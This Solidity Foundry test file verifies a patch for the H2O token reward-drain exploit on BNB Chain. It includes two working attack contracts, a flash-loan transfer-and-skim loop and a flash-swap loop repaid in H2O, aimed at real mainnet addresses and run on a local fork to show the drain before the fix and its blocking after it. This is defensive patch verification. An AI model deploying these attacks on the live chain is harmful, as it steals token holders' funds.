// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.13;

import "forge-std/Test.sol";

// Patch verification for the H2O (Mar 2025) skim()-triggered reward drain.
//
// The fix (patch/fix.diff): H2O.transfer() no longer runs the buy reward for every
// transfer sent by the pair. A new _calulateOnBuy() rewards only the H2O the buyer has
// already paid for: the USDT the pair holds above its reserve, priced like
// PancakeLibrary.getAmountOut (0.25% fee), capped by the H2O that left the reserve.
// skim() returns only the H2O above the reserve and a flash swap repaid in H2O pays no
// USDT in, so neither triggers the reward; a router buy is rewarded exactly as before.
// The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/Token.sol) compiled with
// the on-chain contract's exact compiler settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2025-03-H2O_exp --match-path test/H2O_patch.sol -vv

interface IH2OPatchTest {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
    function pair() external view returns (address);
    function _h2() external view returns (address);
    function _o2() external view returns (address);
    function skim(address to) external;
    function getPair(address tokenA, address tokenB) external view returns (address);
    function flash(address recipient, uint256 amount0, uint256 amount1, bytes calldata data) external;
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
    function token0() external view returns (address);
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

address constant H2O_TOKEN = 0xe9c4D4f095C7943a9ef5EC01AfD1385D011855A1;
address constant BSC_USD = 0x55d398326f99059fF775485246999027B3197955;
address constant PANCAKE_FACTORY_V2 = 0xcA143Ce32Fe78f1f7019d7d551a6402fC5350c73;
address constant PANCAKE_V3_POOL = 0x4f31Fa980a675570939B737Ebdde0471a4Be40Eb;
address constant PANCAKE_ROUTER_V2 = 0x10ED43C718714eb63d5aA57B78B54704E256024E;

/// The DeFiHackLabs attack from test/H2O_exp.sol (AttackerC), so it can run against both
/// versions. Same calls; the console.log is dropped and the H2O balance around the
/// transfer+skim loop is recorded for the assertions.
contract H2OPatchAttacker {
    address pair;
    uint256 public balBeforeLoop;
    uint256 public balAfterLoop;

    function attack() external {
        pair = IH2OPatchTest(PANCAKE_FACTORY_V2).getPair(H2O_TOKEN, BSC_USD);
        IH2OPatchTest(PANCAKE_V3_POOL).flash(address(this), 100000 ether, 0, "");
    }

    function pancakeV3FlashCallback(uint256 fee0, uint256, bytes calldata) external {
        uint256 bal0 = IH2OPatchTest(BSC_USD).balanceOf(address(this));
        IH2OPatchTest(BSC_USD).approve(PANCAKE_ROUTER_V2, type(uint256).max);

        address[] memory path = new address[](2);
        path[0] = BSC_USD;
        path[1] = H2O_TOKEN;
        IH2OPatchTest(PANCAKE_ROUTER_V2).swapExactTokensForTokensSupportingFeeOnTransferTokens(
            bal0, 0, path, address(this), block.timestamp
        );

        balBeforeLoop = IH2OPatchTest(H2O_TOKEN).balanceOf(address(this));
        for (uint256 i = 0; i < 50; i++) {
            uint256 bal = IH2OPatchTest(H2O_TOKEN).balanceOf(address(this));
            IH2OPatchTest(H2O_TOKEN).transfer(pair, bal);
            IH2OPatchTest(pair).skim(address(this));
        }

        uint256 bal1 = IH2OPatchTest(H2O_TOKEN).balanceOf(address(this));
        balAfterLoop = bal1;
        IH2OPatchTest(H2O_TOKEN).approve(PANCAKE_ROUTER_V2, type(uint256).max);

        address[] memory path2 = new address[](2);
        path2[0] = H2O_TOKEN;
        path2[1] = BSC_USD;
        IH2OPatchTest(PANCAKE_ROUTER_V2).swapExactTokensForTokensSupportingFeeOnTransferTokens(
            bal1, 0, path2, address(this), block.timestamp
        );

        IH2OPatchTest(BSC_USD).transfer(PANCAKE_V3_POOL, 100000 ether + fee0);
    }
}

/// A second way to make the pair send H2O without a buy: flash-swap H2O out of the pair and
/// repay it in H2O inside pancakeCall (plus the 0.25% fee), after donating 1 wei of BSC-USD so
/// the pair's BSC-USD balance sits above its reserve. No BSC-USD is paid for the H2O.
contract H2OFlashSwapper {
    address public pair;

    function run(uint256 loops, uint256 h2oOut) external {
        pair = IH2OPatchTest(PANCAKE_FACTORY_V2).getPair(H2O_TOKEN, BSC_USD);
        bool h2oIs0 = IH2OPatchTest(pair).token0() == H2O_TOKEN;
        for (uint256 i = 0; i < loops; i++) {
            IH2OPatchTest(BSC_USD).transfer(pair, 1);
            IH2OPatchTest(pair).swap(h2oIs0 ? h2oOut : 0, h2oIs0 ? 0 : h2oOut, address(this), "x");
        }
    }

    function pancakeCall(address, uint256 amount0, uint256 amount1, bytes calldata) external {
        uint256 out = amount0 > 0 ? amount0 : amount1;
        IH2OPatchTest(H2O_TOKEN).transfer(pair, out * 10000 / 9975 + 1);
    }
}

contract H2OPatchTest is Test {
    uint256 constant SEED = 300 ether;
    string constant PATCHED_RUNTIME = "patch/runtime/0xe9c4d4f095c7943a9ef5ec01afd1385d011855a1.hex";

    address attacker = makeAddr("attacker");
    IH2OPatchTest h2o = IH2OPatchTest(H2O_TOKEN);
    IH2OPatchTest usd = IH2OPatchTest(BSC_USD);

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 47_454_899 - 1);
        vm.label(H2O_TOKEN, "H2O");
        vm.label(BSC_USD, "BSC-USD");
    }

    function _applyPatch() internal {
        vm.etch(H2O_TOKEN, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
        // The fix reads `usdt` (slot 10), which the vulnerable run never read, so the sparse
        // anvil_state.json lacks it. On chain it holds the verified source's initializer value
        // (Token.sol:405, no setter); the Playground overlay sets the same storageOverrides.
        vm.store(H2O_TOKEN, bytes32(uint256(10)), bytes32(uint256(uint160(BSC_USD))));
    }

    /// Same coin-flip grinding as the PoC (test/H2O_exp.sol::_setRandomIn).
    function _setRandomIn(uint256 n) internal {
        while (true) {
            bytes32 r = keccak256(abi.encodePacked(block.timestamp, h2o.pair(), blockhash(block.number - 1)));
            if (uint256(r) % 2 == n) break;
            vm.warp(block.timestamp + 1);
        }
    }

    /// The PoC's testPoC(): seed 300 BSC-USD, attack on the losing flip, then on the winning flip.
    /// Returns the exploit contract, its BSC-USD profit over the seed and the H2O paid out of
    /// the H2O contract's own reserve.
    function _attack() internal returns (H2OPatchAttacker attC, int256 profit, uint256 reservePaidOut) {
        uint256 reserveBefore = h2o.balanceOf(H2O_TOKEN);
        vm.startPrank(attacker);
        // CREATE2: the PoC's plain CREATE address already has code in anvil_state.json
        // (CreateCollision, the reason test/H2O_exp.sol fails offline).
        attC = new H2OPatchAttacker{salt: bytes32(uint256(0x4832))}();
        deal(BSC_USD, address(attC), SEED);
        _setRandomIn(0);
        attC.attack();
        _setRandomIn(1);
        attC.attack();
        vm.stopPrank();
        profit = int256(usd.balanceOf(address(attC))) - int256(SEED);
        reservePaidOut = reserveBefore - h2o.balanceOf(H2O_TOKEN);
    }

    /// Control: on the original code the skim loop drains the H2O reserve and the attack profits.
    function test_vulnerable_skimLoopDrainsReserve() public {
        (H2OPatchAttacker attC, int256 profit, uint256 paidOut) = _attack();
        emit log_named_decimal_uint("vulnerable: H2O before the skim loop", attC.balBeforeLoop(), 18);
        emit log_named_decimal_uint("vulnerable: H2O after the skim loop", attC.balAfterLoop(), 18);
        emit log_named_decimal_uint("vulnerable: H2O paid out of the contract reserve", paidOut, 18);
        emit log_named_decimal_int("vulnerable: attacker profit (BSC-USD)", profit, 18);
        assertGt(attC.balAfterLoop(), attC.balBeforeLoop() * 2, "skim loop more than doubles the H2O");
        assertGt(profit, 20_000 ether, "vulnerable H2O should be drained");
    }

    /// The patched token: the same attack's 50 transfer+skim cycles pay nothing. All that is left
    /// is H2O's ordinary buy reward on the attack's one real buy per run, which the attacker
    /// sells back with the rest (see the Fix section: the buy bonus is larger than the swap fees).
    function test_patched_exploitBlocked() public {
        _applyPatch();
        (H2OPatchAttacker attC, int256 profit, uint256 paidOut) = _attack();
        emit log_named_decimal_uint("patched: H2O before the skim loop", attC.balBeforeLoop(), 18);
        emit log_named_decimal_uint("patched: H2O after the skim loop", attC.balAfterLoop(), 18);
        emit log_named_decimal_uint("patched: H2O paid out of the contract reserve", paidOut, 18);
        emit log_named_decimal_int("patched: attacker profit (BSC-USD)", profit, 18);
        assertEq(attC.balAfterLoop(), attC.balBeforeLoop(), "skim loop gains nothing");
        // Only the buy bonus is paid: at most half of the 5% side-token reward on the H2O bought.
        assertLe(paidOut, attC.balBeforeLoop() * 5 / 200, "reserve pays only the buy bonus");
        assertLt(profit, 22_470 ether / 50, "profit cut by more than 98%");
    }

    /// Runs the flash-swap-repaid-in-H2O loop on both coin flips (so both side tokens are minted
    /// and converted). Returns the H2O the contract's reserve paid out, the side tokens the
    /// swapper received and its H2O gain or loss.
    function _flashSwapLoop() internal returns (uint256 reservePaidOut, uint256 sideMinted, int256 h2oGain) {
        H2OFlashSwapper fs = new H2OFlashSwapper{salt: bytes32(uint256(0x4833))}();
        deal(H2O_TOKEN, address(fs), 10_000_000 ether);
        deal(BSC_USD, address(fs), 1 ether);
        uint256 reserveBefore = h2o.balanceOf(H2O_TOKEN);
        _setRandomIn(0);
        fs.run(20, 10_000_000 ether);
        _setRandomIn(1);
        fs.run(20, 10_000_000 ether);
        reservePaidOut = reserveBefore - h2o.balanceOf(H2O_TOKEN);
        sideMinted = IH2OPatchTest(h2o._h2()).balanceOf(address(fs)) + IH2OPatchTest(h2o._o2()).balanceOf(address(fs));
        h2oGain = int256(h2o.balanceOf(address(fs))) - int256(10_000_000 ether);
    }

    /// Control: on the original code a flash swap repaid in H2O is rewarded like a buy, so the
    /// loop drains the reserve while paying only swap fees in H2O and 40 wei of BSC-USD.
    function test_vulnerable_flashSwapDrainsReserve() public {
        (uint256 paidOut, uint256 side, int256 gain) = _flashSwapLoop();
        emit log_named_decimal_uint("vulnerable flash swaps: H2O paid out of the contract reserve", paidOut, 18);
        emit log_named_decimal_uint("vulnerable flash swaps: side tokens left with the swapper", side, 18);
        emit log_named_decimal_int("vulnerable flash swaps: swapper H2O gain", gain, 18);
        assertGt(paidOut, 1_000_000 ether, "reserve drained");
        assertGt(gain, 0, "swapper ends with more H2O");
    }

    /// The patched token: the same flash-swap loop pays nothing out of the reserve. The reward is
    /// computed on the H2O that the BSC-USD paid in buys at the pair's price; 1 wei of BSC-USD
    /// buys ~1,950 wei of H2O, so 40 loops mint a few thousand wei of side tokens and nothing
    /// more. The swapper only loses the swap fees.
    function test_patched_flashSwapNotRewarded() public {
        _applyPatch();
        (uint256 paidOut, uint256 side, int256 gain) = _flashSwapLoop();
        emit log_named_decimal_uint("patched flash swaps: H2O paid out of the contract reserve", paidOut, 18);
        emit log_named_uint("patched flash swaps: side tokens minted (wei)", side);
        emit log_named_decimal_int("patched flash swaps: swapper H2O gain", gain, 18);
        assertEq(paidOut, 0, "reserve untouched");
        assertLe(side, 10_000, "only dust: the reward on what 40 wei of BSC-USD buys");
        assertLt(gain, 0, "swapper only pays fees");
    }

    /// skim() alone no longer mints side tokens or pays H2O out of the reserve.
    function test_patched_skimIsNotRewarded() public {
        _applyPatch();
        address pair = h2o.pair();
        address user = makeAddr("user");
        deal(H2O_TOKEN, user, 1_000_000 ether);
        uint256 reserveBefore = h2o.balanceOf(H2O_TOKEN);
        uint256 h2Before = IH2OPatchTest(h2o._h2()).balanceOf(user);
        uint256 o2Before = IH2OPatchTest(h2o._o2()).balanceOf(user);

        vm.startPrank(user);
        h2o.transfer(pair, 1_000_000 ether);
        IH2OPatchTest(pair).skim(user);
        vm.stopPrank();

        assertEq(h2o.balanceOf(user), 1_000_000 ether, "skim returns the excess");
        assertEq(IH2OPatchTest(h2o._h2()).balanceOf(user), h2Before, "no H2 minted");
        assertEq(IH2OPatchTest(h2o._o2()).balanceOf(user), o2Before, "no O2 minted");
        assertEq(h2o.balanceOf(H2O_TOKEN), reserveBefore, "reserve untouched");
    }

    /// The buy reward still works: a real buy through the router mints rate% of the H2O bought.
    function test_patched_realBuyStillRewarded() public {
        _applyPatch();
        address buyer = makeAddr("buyer");
        deal(BSC_USD, buyer, 1_000 ether);
        uint256 h2oReserve = h2o.balanceOf(H2O_TOKEN);
        uint256 rate = h2oReserve <= 20_000_000 ether ? 1 : h2oReserve <= 40_000_000 ether ? 2
            : h2oReserve <= 60_000_000 ether ? 3 : h2oReserve <= 80_000_000 ether ? 4
            : h2oReserve <= 100_000_000 ether ? 5 : 0;
        uint256 sideBefore = IH2OPatchTest(h2o._h2()).balanceOf(buyer) + IH2OPatchTest(h2o._o2()).balanceOf(buyer);

        address[] memory path = new address[](2);
        path[0] = BSC_USD;
        path[1] = H2O_TOKEN;
        vm.startPrank(buyer);
        usd.approve(PANCAKE_ROUTER_V2, type(uint256).max);
        IH2OPatchTest(PANCAKE_ROUTER_V2).swapExactTokensForTokensSupportingFeeOnTransferTokens(
            1_000 ether, 0, path, buyer, block.timestamp
        );
        vm.stopPrank();

        uint256 bought = h2o.balanceOf(buyer);
        uint256 minted = IH2OPatchTest(h2o._h2()).balanceOf(buyer) + IH2OPatchTest(h2o._o2()).balanceOf(buyer) - sideBefore;
        emit log_named_decimal_uint("patched: H2O bought for 1,000 BSC-USD", bought, 18);
        emit log_named_decimal_uint("patched: side tokens minted as buy reward", minted, 18);
        emit log_named_uint("patched: reward rate (%)", rate);
        assertGt(bought, 0, "buy delivers H2O");
        assertGt(rate, 0, "reward band active at the fork block");
        assertEq(minted, bought * rate / 100, "buy reward unchanged");
    }
}
